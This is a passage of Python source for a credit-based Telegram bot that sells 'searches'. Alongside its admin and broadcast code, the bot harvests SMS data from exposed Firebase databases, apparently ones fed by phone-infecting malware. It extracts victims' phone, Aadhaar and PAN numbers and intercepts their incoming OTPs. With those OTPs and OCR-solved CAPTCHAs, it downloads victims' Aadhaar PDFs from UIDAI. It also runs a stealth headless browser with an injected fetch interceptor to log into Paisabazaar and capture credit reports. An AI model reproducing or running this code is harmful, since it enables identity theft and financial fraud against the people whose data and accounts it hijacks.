            expiry_dt = _parse_iso_ist(expiry_str)
            if expiry_dt > now:
                days_left = max(1, int(((expiry_dt - now).total_seconds() + 86399) // 86400))
        except Exception:
            pass
    plan_name = format_plan_display(user_doc, days_left)
    if user_doc.get('banned'):
        subscription_display = "Banned"
    elif user_doc.get('lifetime'):
        subscription_display = "Lifetime Unlimited\n<b>Expiry:</b> Forever (No Expiry)"
    elif expiry_dt and expiry_dt > now:
        formatted_exp = expiry_dt.strftime("%d-%b-%Y at %I:%M %p IST")
        subscription_display = f"<b>{plan_name}</b>\n<b>Expiry:</b> {formatted_exp} ({days_left}d left)"
    else:
        cr = user_doc.get('credits', 0)
        subscription_display = f"{int(cr)} Searches"

    text = (
        f"── <b>PROFILE OVERVIEW</b> ──\n\n"
        f"<b>Name:</b> {first_name}\n"
        f"<b>Username:</b> {username_display}\n"
        f"<b>User ID:</b> <code>{uid}</code>\n"
        f"<b>Total Searches:</b> {searches}\n"
        f"<b>Subscription:</b> {subscription_display}\n"
        f"<b>Referrals:</b> {user_doc.get('referral_count', 0)}"
    )
    kb = {
        'inline_keyboard': [
            [{'text': '✏️  Edit User', 'callback_data': f'edit_user_{uid}'}],
            [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
        ]
    }
    if message_id:
        edit_message(chat_id, message_id, text, reply_markup=kb)
    else:
        send_message(chat_id, text, reply_markup=kb)

def show_users_page(chat_id, page=0, message_id=None):
    now = now_ist()
    all_docs = list(users_col.find({}).sort("joined", -1))
    total = len(all_docs)
    total_pages = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page = max(0, min(page, total_pages - 1))
    chunk = all_docs[page * PAGE_SIZE:(page + 1) * PAGE_SIZE]
    lines = [f"👥 <b>Total Users: {total}</b>\n"]
    for i, u in enumerate(chunk, start=page * PAGE_SIZE + 1):
        uid = u['_id']
        name = u.get('first_name', 'Unknown')
        uname = u.get('username')
        uname_str = f" (@{uname})" if uname else ""
        expiry_str = u.get('expiry')
        expiry_dt = None
        if expiry_str and not u.get('lifetime'):
            try:
                expiry_dt = _parse_iso_ist(expiry_str)
            except Exception:
                pass
        is_unlimited = u.get('lifetime') or (expiry_dt and expiry_dt > now)
        plan_str = "Unlimited" if is_unlimited else f"{int(u.get('credits', 0))} searches"
        lines.append(f"{i}. <b>{name}</b>{uname_str}\n    → ID: <code>{uid}</code> | Plan: {plan_str}")
    lines.append(f"\nPage {page + 1} of {total_pages}")
    nav = []
    if page > 0:
        nav.append({'text': '⬅️ Prev', 'callback_data': f'panel_users_{page - 1}'})
    if page < total_pages - 1:
        nav.append({'text': 'Next ➡️', 'callback_data': f'panel_users_{page + 1}'})
    kb = {'inline_keyboard': [nav, [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]]}
    edit_message(chat_id, message_id, "\n".join(lines), reply_markup=kb)

def run_background_broadcast(admin_chat_id, status_msg_id, broadcast_msg_id=None, message_text=None, photo_file_id=None):
    users = list(users_col.find({}, {"_id": 1}))
    total_targets = max(1, len(users))
    u_success = 0
    u_failed = 0
    processed = 0
    last_update_time = 0.0

    def send_to_user(user_id):
        try:
            if broadcast_msg_id:
                res = copy_message(user_id, admin_chat_id, broadcast_msg_id)
            elif photo_file_id:
                res = send_photo(user_id, photo_file_id, caption=message_text or "")
            else:
                res = send_message(user_id, message_text or "<b>🔊 Broadcast</b>")
            return bool(res and res.get('ok'))
        except Exception:
            return False

    with ThreadPoolExecutor(max_workers=min(30, total_targets)) as executor:
        futures = {executor.submit(send_to_user, str(doc["_id"])): str(doc["_id"]) for doc in users}
        for future in as_completed(futures):
            if future.result():
                u_success += 1
            else:
                u_failed += 1
            processed += 1
            now = time.time()
            if now - last_update_time >= 3.0 or processed == total_targets:
                last_update_time = now
                progress = (processed / total_targets) * 100
                try:
                    edit_message(
                        admin_chat_id,
                        status_msg_id,
                        f"📢 <b>Broadcast in Progress</b>\n{DIVIDER}\n"
                        f"⏳ <b>Progress:</b> <code>{progress:.1f}%</code>\n"
                        f"├ 📈 Sent: <code>{u_success}</code>\n"
                        f"└ 📉 Failed: <code>{u_failed}</code>\n"
                        f"📊 <b>Processed:</b> <code>{processed}/{total_targets}</code>"
                    )
                except Exception:
                    pass

    edit_message(
        admin_chat_id,
        status_msg_id,
        f"✅ <b>Broadcast Complete</b>\n{DIVIDER}\n"
        f"├ 📈 Sent: <code>{u_success}</code>\n"
        f"└ 📉 Failed: <code>{u_failed}</code>"
    )

def handle_owner_command(chat_id, cmd_text):
    parts = cmd_text.strip().split()
    cmd = parts[0].lower()

    if cmd in ('/admin', '/panel'):
        text, kb = build_admin_panel_text()
        send_message(chat_id, text, reply_markup=kb)
        return True

    if cmd == '/send' and len(parts) == 3:
        try:
            target_id = int(parts[1])
            amount = int(parts[2])
            if amount == -1:
                add_credits(target_id, 0, make_lifetime=True)
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ done ]</b>\n\n◆  Granted Lifetime to <code>{target_id}</code>")
            else:
                add_credits(target_id, amount)
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ done ]</b>\n\n◆  Sent {amount} credits to <code>{target_id}</code>")
        except ValueError:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Usage: /send USERID AMOUNT")
        return True

    if cmd == '/balance' and len(parts) == 2:
        try:
            uid = int(parts[1])
            cr = get_credits(uid)
            cr_display = "Lifetime" if cr == float('inf') else str(int(cr))
            send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ balance ]</b>\n\n◆  User    —  <code>{uid}</code>\n◆  Credits —  {cr_display}")
        except ValueError:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Usage: /balance USERID")
        return True

    if cmd == '/key':
        try:
            amount = int(parts[1]) if len(parts) >= 2 else 1
        except ValueError:
            amount = 1
        set_session(chat_id, 'key_type', {'key_amount': amount})
        type_kb = {
            'inline_keyboard': [
                [{'text': '🔢  Limited (Credits)', 'callback_data': f'key_limited_{amount}'}],
                [{'text': '♾️  Unlimited (Lifetime)', 'callback_data': f'key_unlimited_{amount}'}],
                [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
            ]
        }
        send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ generate key ]</b>\n\n◆  Amount — {amount} key(s)", reply_markup=type_kb)
        return True

    if cmd == '/broadcast':
        msg_text = cmd_text[10:].strip()
        if msg_text:
            status_res = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Starting Broadcast...</b>")
            status_msg_id = status_res.get('result', {}).get('message_id') if status_res and status_res.get('ok') else None
            threading.Thread(target=run_background_broadcast, args=(chat_id, status_msg_id, None, msg_text, None), daemon=True).start()
        else:
            set_session(chat_id, 'awaiting_broadcast_target_choice', {})
            target_kb = {
                'inline_keyboard': [
                    [{'text': '📢 All Users', 'callback_data': 'broadcast_select_all'}],
                    [{'text': '👤 Single User', 'callback_data': 'broadcast_select_single'}],
                    [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
                ]
            }
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 📣 Send Broadcast To ]</b>", reply_markup=target_kb)
        return True

    return False

# ============== FIREBASE HELPERS (FIXED DETECTION) ==============
def parse_firebase_links(text: str):
    found_links = []
    raw_parts = re.split(r'[\s,\n]+', text or "")
    for part in raw_parts:
        part = part.strip()
        if not part or part.startswith("#"):
            continue
        part = re.sub(r'^https?://', '', part, flags=re.IGNORECASE)
        part = part.split('https:')[0].split('http:')[0].split('/')[0].split(':')[0].strip()
        if part and ("firebaseio.com" in part or "firebasedatabase.app" in part):
            clean_url = f"https://{part}/"
            if clean_url not in found_links:
                found_links.append(clean_url)
    return found_links

def extract_phones_from_messages(messages_obj):
    if not messages_obj:
        return []
    ordered = []
    seen = set()
    if isinstance(messages_obj, dict):
        items = list(reversed(list(messages_obj.values())))
    elif isinstance(messages_obj, list):
        items = list(reversed(messages_obj))
    else:
        items = [messages_obj]
    for item in items:
        if isinstance(item, dict):
            priority_parts = [str(item.get(k) or "") for k in ("phone","number","mobile","phoneNumber","recipient","to","address","sender","title")]
            body_parts = [str(item.get(k) or "") for k in ("body","message","msg","text","sms","content")]
            chunks = priority_parts + body_parts
        else:
            chunks = [str(item)]
        for chunk in chunks:
            for match in re.findall(r'\b(?:\+91|91|0)?([6-9]\d{9})\b', chunk):
                if match not in seen:
                    seen.add(match)
                    ordered.append(match)
    return ordered

def extract_pan_candidates_from_messages(messages_obj):
    if not messages_obj:
        return []
    raw_text = json.dumps(messages_obj)
    found, seen = [], set()
    for p in re.findall(r'\b[A-Z]{5}[0-9]{4}[A-Z]\b', raw_text.upper()):
        if p not in seen:
            seen.add(p)
            found.append(p)
    return found

def _is_valid_aadhaar(cand: str) -> bool:
    if not cand or len(cand) != 12 or not cand.isdigit():
        return False
    if cand[0] not in "23456789":
        return False
    if len(set(cand)) < 4:
        return False
    return True

def _extract_aadhaar_candidates(messages_obj, explicit_phones=None):
    if not messages_obj:
        return []
    explicit_phones = set(explicit_phones or ())
    candidates = []
    seen = set()

    texts = []
    if isinstance(messages_obj, dict):
        items = list(reversed(list(messages_obj.values())))
    elif isinstance(messages_obj, list):
        items = list(reversed(messages_obj))
    else:
        items = [messages_obj]

    for item in items:
        if isinstance(item, dict):
            for k in ("body","message","msg","text","sms","content"):
                v = item.get(k)
                if v:
                    texts.append(str(v))
        else:
            texts.append(str(item))

    for txt in texts:
        for m in re.finditer(r"(?<!\d)(\d{12})(?!\d)", txt):
            cand = m.group(1)
            if not _is_valid_aadhaar(cand):
                continue
            if cand.startswith("91") and cand[2:] in explicit_phones:
                continue
            if cand[:10] in explicit_phones:
                continue
            if cand in seen:
                continue
            seen.add(cand)
            candidates.append(cand)

    return candidates

def _extract_name_dob_from_device(dev: dict):
    msgs = dev.get("msgs") or {}
    texts = []
    if isinstance(msgs, dict):
        for m in msgs.values():
            if isinstance(m, dict):
                for k in ("body", "message", "msg", "text", "sms", "content"):
                    v = m.get(k)
                    if v:
                        texts.append(str(v))
            else:
                texts.append(str(m))
    elif isinstance(msgs, list):
        for m in msgs:
            if isinstance(m, dict):
                for k in ("body", "message", "msg", "text", "sms", "content"):
                    v = m.get(k)
                    if v:
                        texts.append(str(v))
            else:
                texts.append(str(m))

    name = ""
    dob = ""
    for txt in texts:
        if not name:
            m = re.search(r"(?:name|holder|customer)\s*[:=-]\s*([A-Za-z][A-Za-z .]{1,40})", txt, re.IGNORECASE)
            if m:
                name = m.group(1).strip()
        if not dob:
            d = re.search(r"\b(\d{2})[-/](\d{2})[-/](\d{4})\b", txt)
            if d:
                dob = f"{d.group(1)}-{d.group(2)}-{d.group(3)}"
        if name and dob:
            break

    return name, dob

def extract_device_tag(cdata: dict, msgs: dict, cid: str):
    if isinstance(msgs, dict):
        for _, m_val in reversed(list(msgs.items())):
            if isinstance(m_val, dict):
                sender = str(m_val.get("sender") or m_val.get("address") or m_val.get("title") or "").strip()
                if sender:
                    tag = re.sub(r"[^A-Za-z0-9_]", "", sender).upper()
                    if tag:
                        return f"@{tag[:12]}"
    if isinstance(cdata, dict):
        raw_tag = str(cdata.get("name") or cdata.get("model") or cdata.get("device") or "").strip()
        if raw_tag:
            tag = re.sub(r"[^A-Za-z0-9_]", "", raw_tag).upper()
            if tag:
                return f"@{tag[:12]}"
    return f"@{cid[:8].upper()}"

def extract_otp_from_messages(messages_obj, known_keys: set = None):
    if not isinstance(messages_obj, dict):
        return None
    known_keys = known_keys or set()
    for msg_key, msg_val in reversed(list(messages_obj.items())):
        if msg_key in known_keys or not isinstance(msg_val, dict):
            continue
        txt = " ".join(str(msg_val.get(k) or "") for k in ("body","message","msg","text","sms","content"))
        for code_match in re.findall(r'\b\d{6}\b', txt):
            if code_match not in ("000000","123456","111111","999999"):
                return code_match
    return None

async def _get_fb_session():
    return aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=OTP_TIMEOUT + 5),
        headers={"User-Agent": "Mozilla/5.0"},
    )

async def _snapshot_known_keys(session, fb_url, cid):
    try:
        async with session.get(f'{fb_url}messages/{cid}.json?shallow=true', timeout=5) as r:
            k_data = await r.json(content_type=None)
            if isinstance(k_data, dict):
                return set(k_data.keys())
    except Exception:
        pass
    return set()

async def collect_next_firebase_batch(fb_urls, processed_cids: set, max_devices: int = MAX_BATCH_DEVICES):
    batch = []
    if not fb_urls:
        return batch
    timeout = aiohttp.ClientTimeout(total=12)
    async with aiohttp.ClientSession(timeout=timeout, headers={"User-Agent": "Mozilla/5.0"}) as session:
        for fb_url in fb_urls:
            if len(batch) >= max_devices:
                break
            panel_name = fb_url.split("//")[1].split(".")[0] if "//" in fb_url else fb_url
            db_short_id = panel_name[:8]
            try:
                async with session.get(f"{fb_url}clients.json") as r:
                    clients_data = await r.json(content_type=None) or {}
            except Exception:
                continue
            if not isinstance(clients_data, dict):
                continue
            online_targets = []
            for cid, cdata in clients_data.items():
                cid_str = str(cid)
                device_key = f"{db_short_id}:{cid_str}"
                if device_key in processed_cids or cid_str in processed_cids:
                    continue
                is_online = isinstance(cdata, dict) and (
                    cdata.get("status") is True or str(cdata.get("status")).lower() == "true"
                )
                if is_online:
                    online_targets.append((cid_str, cdata, device_key))
            if not online_targets:
                continue
            remaining = max_devices - len(batch)
            fetch_sem = asyncio.Semaphore(30)
            async def _fetch_one(cid_str, cdata, device_key):
                async with fetch_sem:
                    msgs, known_keys = {}, set()
                    try:
                        async with session.get(f'{fb_url}messages/{cid_str}.json?orderBy="$key"&limitToLast=25') as m_req:
                            m_data = await m_req.json(content_type=None)
                            if isinstance(m_data, dict):
                                msgs = m_data
                                known_keys = set(m_data.keys())
                    except Exception:
                        return None
                    phones = extract_phones_from_messages(msgs)
                    aadhaar_ids = _extract_aadhaar_candidates(msgs, explicit_phones=phones)
                    pans = extract_pan_candidates_from_messages(msgs)
                    tag = extract_device_tag(cdata, msgs, cid_str)
                    ack_match = re.search(r"\b(FOS[A-Z0-9]+)\b", json.dumps(msgs), re.IGNORECASE)
                    ack_num = ack_match.group(1).upper() if ack_match else ""
                    return {
                        "device_key": device_key, "firebase_url": fb_url,
                        "panel": panel_name, "db_short_id": db_short_id,
                        "cid": cid_str, "tag": tag, "msgs": msgs,
                        "phones": phones, "pans": pans,
                        "twelve_digit_ids": aadhaar_ids,
                        "ack_num": ack_num, "known_keys": known_keys,
                    }
            fetched = await asyncio.gather(*(_fetch_one(*t) for t in online_targets[:remaining]))
            for dev in fetched:
                if dev is None:
                    continue
                if len(batch) >= max_devices:
                    break
                batch.append(dev)
                processed_cids.add(dev["device_key"])
                processed_cids.add(dev["cid"])
    return batch

async def wait_for_device_otp_30s(session, fb_url, cid, known_keys, timeout_sec=OTP_TIMEOUT, stop_check=None, also_accept=()):
    deadline = time.monotonic() + timeout_sec
    also_accept = set(also_accept or ())
    while time.monotonic() < deadline:
        if stop_check and stop_check():
            return None
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        await asyncio.sleep(min(OTP_POLL_INTERVAL, max(0.1, remaining)))
        if stop_check and stop_check():
            return None
        try:
            async with session.get(f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast=15') as r:
                msgs = await r.json(content_type=None)
                if not isinstance(msgs, dict):
                    continue
                otp_found = extract_otp_from_messages(msgs, known_keys=known_keys)
                if otp_found:
                    return otp_found
                for msg_val in msgs.values():
                    if not isinstance(msg_val, dict):
                        continue
                    txt = " ".join(str(msg_val.get(k) or "") for k in ("body","message","msg","text","sms","content")).upper()
                    if "OTP" not in txt and "ONE TIME" not in txt and "VERIFICATION" not in txt:
                        continue
                    for code_match in re.findall(r'\b(\d{6})\b', txt):
                        if code_match in also_accept or code_match in known_keys:
                            continue
                        if code_match in ("000000","123456","111111","999999"):
                            continue
                        return code_match
        except Exception:
            pass
    return None

# ============== UIDAI TATHYA HELPERS (auto 2-OTP Aadhaar download) ==============
_uidai_ocr_solver = None
_uidai_ocr_solver_beta = None

def _get_uidai_ocr():
    global _uidai_ocr_solver, _uidai_ocr_solver_beta
    if _uidai_ocr_solver is None:
        import ddddocr
        _uidai_ocr_solver = ddddocr.DdddOcr(show_ad=False)
        _uidai_ocr_solver_beta = ddddocr.DdddOcr(beta=True, show_ad=False)
    return _uidai_ocr_solver, _uidai_ocr_solver_beta

def _solve_uidai_captcha(image_bytes: bytes) -> str:
    try:
        import io
        from PIL import Image, ImageFilter, ImageEnhance, ImageOps
        solver, solver_beta = _get_uidai_ocr()
        try:
            img = Image.open(io.BytesIO(image_bytes))
            if img.mode != 'L':
                img = img.convert('L')
            w, h = img.size
            img = img.resize((w * 2, h * 2), Image.LANCZOS)
            img = img.filter(ImageFilter.MedianFilter(size=3))
            img = ImageEnhance.Contrast(img).enhance(2.0)
            img = ImageEnhance.Sharpness(img).enhance(2.0)
            img = img.point(lambda p: 255 if p > 140 else 0)
            img = ImageOps.autocontrast(img, cutoff=5)
            buf = io.BytesIO()
            img.save(buf, format='PNG', optimize=True)
            res = solver_beta.classification(buf.getvalue())
            if res and len(res) >= 4:
                res = ''.join(c for c in res if c.isalnum())
                if len(res) >= 4:
                    return res[:6]
        except Exception:
            pass
        return ''.join(c for c in str(solver.classification(image_bytes) or '') if c.isalnum())
    except Exception:
        return ""

def _uidai_headers(request_id: str, mobile_mode: bool = False) -> dict:
    if mobile_mode:
        return {
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en_IN",
            "Content-Type": "application/json",
            "appid": "MYAADHAAR",
            "x-request-id": request_id,
            "Origin": "https://myaadhaar.uidai.gov.in",
            "Referer": "https://myaadhaar.uidai.gov.in/",
            "User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Mobile Safari/537.36",
            "sec-ch-ua": '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": '"Android"',
            "Connection": "keep-alive",
        }
    return {
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en_IN",
        "Content-Type": "application/json",
        "appID": "MYAADHAAR",
        "X-Request-ID": request_id,
        "Origin": "https://myaadhaar.uidai.gov.in",
        "Referer": "https://myaadhaar.uidai.gov.in/",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36",
        "sec-ch-ua": '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "Connection": "keep-alive",
    }

def _fetch_uidai_captcha(session, headers, captcha_length: int = 6):
    url = "https://tathya.uidai.gov.in/audioCaptchaService/api/captcha/v3/generation"
    payload = {"captchaLength": str(captcha_length), "captchaType": "2", "audioCaptchaRequired": True}
    try:
        r = session.post(url, json=payload, headers=headers, timeout=20)
        r.raise_for_status()
        try:
            data = r.json()
        except ValueError:
            return False, "UIDAI non-JSON captcha response"
        if not data.get("imageBase64") or not data.get("transactionId"):
            return False, "UIDAI captcha generation failed"
        return True, {
            "captcha_txn_id": data["transactionId"],
            "image_bytes": base64.b64decode(data["imageBase64"]),
        }
    except Exception as e:
        return False, f"Captcha fetch error: {e}"

def uidai_retrieve_otp_request(name_candidates, dob, mobile):
    import uuid as _uuid
    from curl_cffi import requests as _curl_requests

    digits = re.sub(r"\D", "", str(mobile or ""))
    if len(digits) != 10:
        return False, "Invalid 10-digit mobile for UIDAI retrieval"

    if not name_candidates:
        name_candidates = ["Mr", "Mrs"]

    sess = _curl_requests.Session(impersonate="chrome")
    last_err = "Failed to send retrieve OTP"
    captcha_attempts = 0
    max_captcha_attempts = 15

    for full_name in name_candidates:
        captcha_retries = 0
        while captcha_retries < 5 and captcha_attempts < max_captcha_attempts:
            captcha_attempts += 1
            req_id = str(_uuid.uuid4())
            headers = _uidai_headers(req_id, mobile_mode=False)

            ok, cap_res = _fetch_uidai_captcha(sess, headers, captcha_length=6)
            if not ok:
                last_err = cap_res
                captcha_retries += 1
                continue

            cap_val = _solve_uidai_captcha(cap_res["image_bytes"])
            if not cap_val or len(cap_val) != 6:
                last_err = f"OCR rejected '{cap_val}'"
                captcha_retries += 1
                continue

            details_payload = {
                "name": full_name,
                "mobileNumber": digits,
                "dob": dob if dob else None,
                "email": None,
                "captcha": cap_val,
                "captchaTxnId": cap_res["captcha_txn_id"],
                "option": "EID",
                "otp": None,
                "otpTxnId": None,
                "resendOtp": False,
            }

            try:
                r = sess.post(
                    "https://tathya.uidai.gov.in/retrieveEidUid/ext/v1/generic/retrieveuideid",
                    json=details_payload, headers=headers, timeout=25,
                )
                try:
                    rj = r.json()
                except ValueError:
                    last_err = "UIDAI non-JSON on EID search"
                    captcha_retries += 1
                    continue

                res_data = rj.get("responseData") or {}
                if rj.get("status") == "Success" or res_data.get("otpSent"):
                    otp_txn_id = res_data.get("otpTxnId")
                    if otp_txn_id:
                        return True, {
                            "session": sess,
                            "otp_txn_id": otp_txn_id,
                            "name_used": full_name,
                            "captcha_val": cap_val,
                            "details_payload": details_payload,
                            "headers": headers,
                        }

                msg = res_data.get("message") or rj.get("message") or ""
                if msg:
                    last_err = msg
                if msg and "technical difficulties" in msg.lower():
                    return False, f"UIDAI technical difficulties: {msg}"
                if msg and any(x in msg.lower() for x in ["mismatch", "no record", "validation failed", "invalid"]):
                    break
                captcha_retries += 1
            except Exception as e:
                last_err = f"Retrieve request error: {e}"
                captcha_retries += 1

    return False, last_err

def uidai_retrieve_otp_verify(state, otp_code):
    try:
        payload = dict(state["details_payload"])
        payload["otp"] = str(otp_code).strip()
        payload["otpTxnId"] = state["otp_txn_id"]
        payload["captcha"] = state["captcha_val"]

        r = state["session"].post(
            "https://tathya.uidai.gov.in/retrieveEidUid/ext/v1/generic/retrieveuideid",
            json=payload, headers=state["headers"], timeout=45,
        )
        rj = r.json()
        if rj.get("status") != "Success":
            msg = (rj.get("responseData") or {}).get("message") or rj.get("message") or "Incorrect OTP"
            return False, f"EID OTP verify failed: {msg}"
        rd = rj.get("responseData") or {}
        eid = rd.get("eidNumber") or rd.get("uidNumber") or rd.get("aadhaarNumber")
        if not eid:
            return False, "UIDAI did not return an EID"
        return True, {
            "eid": eid,
            "name": rd.get("name") or "",
            "uid": rd.get("uidNumber") or rd.get("aadhaarNumber") or eid,
        }
    except Exception as e:
        return False, f"EID OTP verify error: {e}"

def uidai_download_otp_request(eid: str):
    import uuid as _uuid
    from curl_cffi import requests as _curl_requests

    if not eid:
        return False, "Missing EID for Aadhaar download"

    sess = _curl_requests.Session(impersonate="chrome")
    req_id = str(_uuid.uuid4())
    headers = _uidai_headers(req_id, mobile_mode=True)

    last_err = "Failed to send download OTP"
    captcha_attempts = 0

    while captcha_attempts < 15:
        captcha_attempts += 1
        ok, cap_res = _fetch_uidai_captcha(sess, headers, captcha_length=6)
        if not ok:
            last_err = cap_res
            continue

        cap_val = _solve_uidai_captcha(cap_res["image_bytes"])
        if not cap_val or len(cap_val) != 6:
            last_err = f"OCR rejected '{cap_val}'"
            continue

        otp_payload = {
            "eidNumber": eid,
            "idType": "eid",
            "captchaTxnId": cap_res["captcha_txn_id"],
            "captchaValue": cap_val,
            "resendOTP": False,
            "transactionId": req_id,
        }
        try:
            r = sess.post(
                "https://tathya.uidai.gov.in/unifiedAppAuthService/api/v2/generate/aadhaar/otp",
                json=otp_payload, headers=headers, timeout=45,
            )
            rj = r.json()
            if rj.get("status") == "Success" and rj.get("txnId"):
                return True, {
                    "session": sess,
                    "otp_txn_id": rj["txnId"],
                    "eid": eid,
                    "request_id": req_id,
                    "headers": headers,
                }
            msg = rj.get("message") or (rj.get("responseData") or {}).get("message") or "OTP generation failed"
            last_err = msg
            if "technical difficulties" in msg.lower():
                return False, f"UIDAI technical difficulties: {msg}"
        except Exception as e:
            last_err = f"Download OTP request error: {e}"

    return False, last_err

def uidai_download_otp_verify(state, otp_code):
    try:
        payload = {
            "eid": state["eid"],
            "mask": False,
            "otp": str(otp_code).strip(),
            "otpTxnId": state["otp_txn_id"],
        }
        headers = dict(state["headers"])
        headers["transactionId"] = state["request_id"]

        r = state["session"].post(
            "https://tathya.uidai.gov.in/downloadAadhaarService/api/aadhaar/download",
            json=payload, headers=headers, timeout=60,
        )
        rj = r.json()
        if rj.get("status") != "Success":
            msg = (rj.get("responseData") or {}).get("message") or rj.get("message") or "Download failed"
            return False, f"Aadhaar download failed: {msg}"
        pdf_b64 = (rj.get("data") or {}).get("aadhaarPdf")
        if not pdf_b64:
            return False, "UIDAI returned no aadhaarPdf"
        pdf_bytes = base64.b64decode(pdf_b64)
        if not pdf_bytes.startswith(b"%PDF"):
            return False, "Downloaded payload is not a PDF"
        clean_eid = re.sub(r"\D", "", str(state["eid"]))[-4:] or "aadhaar"
        return True, (f"aadhaar_{clean_eid}.pdf", pdf_bytes)
    except Exception as e:
        return False, f"Aadhaar download verify error: {e}"

# ============== SELENIUM PAISABAZAAR EXTRACTOR ENGINE ==============
def get_driver():
    profile = random.choice(USER_AGENTS)
    options = Options()
    options.add_argument("--headless=new")
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
    options.add_experimental_option("useAutomationExtension", False)
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--disable-gpu")
    options.add_argument("--ignore-certificate-errors")
    options.add_argument(f"--user-agent={profile['ua']}")
    options.add_argument(f"--lang={profile['languages'][0]}")
    options.add_argument("--log-level=3")
    options.add_argument("--silent")
    options.add_argument("--disable-logging")

    service = Service(log_output=os.devnull)
    driver = webdriver.Chrome(options=options, service=service)

    js_interceptor = """
    (function() {
        window.__CAPTURED_APIS__ = window.__CAPTURED_APIS__ || {};
        var origFetch = window.fetch;
        if (origFetch) {
            window.fetch = async function() {
                var args = arguments;
                var res = await origFetch.apply(this, args);
                try {
                    var u = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url ? args[0].url : '');
                    if (u && (u.includes('creditReport') || u.includes('customer') || u.includes('bureau') || u.includes('overview'))) {
                        var clone = res.clone();
                        var json = await clone.json();
                        window.__CAPTURED_APIS__[u] = json;
                    }
                } catch(e){}
                return res;
            };
        }
    })();
    """
    try:
        driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {"source": js_interceptor})
    except Exception:
        pass
    return driver

def initiate_paisabazaar_login(driver, mobile):
    url = "https://creditreport.paisabazaar.com/credit-report/apply"
    driver.get(url)
    mobile_field = None
    start_wait = time.time()

    while time.time() - start_wait < 15:
        iframes = driver.find_elements(By.TAG_NAME, "iframe")
        for idx, iframe in enumerate(iframes):
            try:
                driver.switch_to.frame(iframe)
                mobile_field = driver.find_element(
                    By.XPATH,
                    "//input[contains(@placeholder,'Mobile') or @type='tel' or @name='mobile' or @name='phone']"
                )
                break
            except NoSuchElementException:
                driver.switch_to.default_content()

        if mobile_field:
            break

        try:
            mobile_field = driver.find_element(
                By.XPATH,
                "//input[contains(@placeholder,'Mobile') or @type='tel' or @name='mobile' or @name='phone']"
            )
            break
        except NoSuchElementException:
            pass

        time.sleep(1)

    if not mobile_field:
        return False, "Mobile input field not found on portal."

    try:
        mobile_field.click()
        mobile_field.send_keys(Keys.CONTROL + "a")
        mobile_field.send_keys(Keys.BACKSPACE)
        mobile_field.send_keys(mobile)
        driver.execute_script("""
            var el = arguments[0];
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
            el.blur();
        """, mobile_field)
    except Exception as e:
        return False, f"Mobile input error: {e}"

    try:
        mobile_field.send_keys(Keys.ENTER)
    except Exception:
        pass

    try:
        btn = driver.find_element(
            By.XPATH,
            "//button[contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'get otp')"
            " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'continue')]"
        )
        driver.execute_script("arguments[0].click();", btn)
    except Exception:
        pass

    return True, "OTP Sent"

def submit_paisabazaar_otp_and_extract(driver, otp):
    try:
        otp_boxes = driver.find_elements(By.CSS_SELECTOR, "input[maxlength='1'], input.otp")
        if len(otp_boxes) >= len(otp):
            for i, ch in enumerate(otp):
                otp_boxes[i].click()
                otp_boxes[i].send_keys(ch)
        else:
            otp_field = driver.find_element(
                By.XPATH,
                "//input[@type='tel' or @name='otp' or @id='otp' or contains(@placeholder,'OTP') or contains(@placeholder,'otp')]"
            )
            otp_field.clear()
            otp_field.send_keys(otp)
            otp_field.send_keys(Keys.ENTER)

        try:
            verify = driver.find_element(
                By.XPATH,
                "//button[contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'verify')"
                " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'submit')"
                " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'login')]"
            )
            driver.execute_script("arguments[0].click();", verify)
        except Exception:
            pass
    except Exception as e:
        return False, f"OTP submission failed: {e}"

    time.sleep(2)
    driver.switch_to.default_content()
    driver.get("https://creditreport.paisabazaar.com/bureau/report-analysis")

    profile = None
    start_time = time.time()
    while time.time() - start_time < 10:
        try:
            captured = driver.execute_script("""
                var res = window.__CAPTURED_APIS__ || {};
